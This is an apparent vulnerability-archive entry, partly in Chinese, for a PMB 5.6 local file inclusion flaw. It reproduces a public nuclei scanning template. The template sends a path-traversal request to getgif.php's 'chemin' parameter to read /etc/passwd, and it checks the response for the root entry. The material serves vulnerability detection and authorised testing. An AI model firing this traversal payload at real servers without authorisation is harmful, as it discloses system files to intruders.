---
title: 'pmb-local-file-disclosure: PMB 5.6 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: PMB 5.6
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/pmb-local-file-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/4l4PrP01nGqHkF46AXBc6r9n1QWPyRMGe5WseORUq7L6MMNdY4h4Tl9oC972LB1fVEO47KTtdhzLz6opx7_ktuHaw_I2khlzKfUgiJfA
references:
- https://www.vulncheck.com/advisories/pmb-chemin-local-file-disclosure
- https://beaglesecurity.com/blog/vulnerability/pmb-chemin-local-file-disclosure.html
- https://s4e.io/tools/pmb-local-file-inclusion-lfi
- https://beaglesecurity.com/blog/web-application-vulnerabilities-index.html
---

# pmb-local-file-disclosure: PMB 5.6 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4l4PrP01nGqHkF46AXBc6r9n1QWPyRMGe5WseORUq7L6MMNdY4h4Tl9oC972LB1fVEO47KTtdhzLz6opx7_ktuHaw_I2khlzKfUgiJfA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：PMB 5.6
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

PMB 5.6 is vulnerable to local file inclusion.

## PoC

```yaml
id: pmb-local-file-disclosure

info:
  name: PMB 5.6 - Local File Inclusion
  author: dhiyaneshDk
  severity: high
  description: PMB 5.6 is vulnerable to local file inclusion.
  reference:
    - https://www.exploit-db.com/exploits/49054
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: lfi,pmb,edb,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/pmb/opac_css/getgif.php?chemin=../../../../../../etc/passwd&nomgif={{rand_base(4)}}'

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "root:.*:0:0:"

      - type: status
        status:
          - 200
# digest: 4b0a0048304602210094205a636a249e88278cdc00d420a95e6f06102ee0f6dca98eedd45d492bca52022100bb62197726817f6bea754808f9ddf3cf7d7657fd3a8e770b9ba5df3fa962454d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_pmb-local-file-disclosure-pmb-5-6-local-file-inclusion.yaml`](../../pocs/2025/2025_pmb-local-file-disclosure-pmb-5-6-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/pmb-local-file-disclosure.yaml
- https://www.vulncheck.com/advisories/pmb-chemin-local-file-disclosure
- https://beaglesecurity.com/blog/vulnerability/pmb-chemin-local-file-disclosure.html
- https://s4e.io/tools/pmb-local-file-inclusion-lfi
- https://beaglesecurity.com/blog/web-application-vulnerabilities-index.html
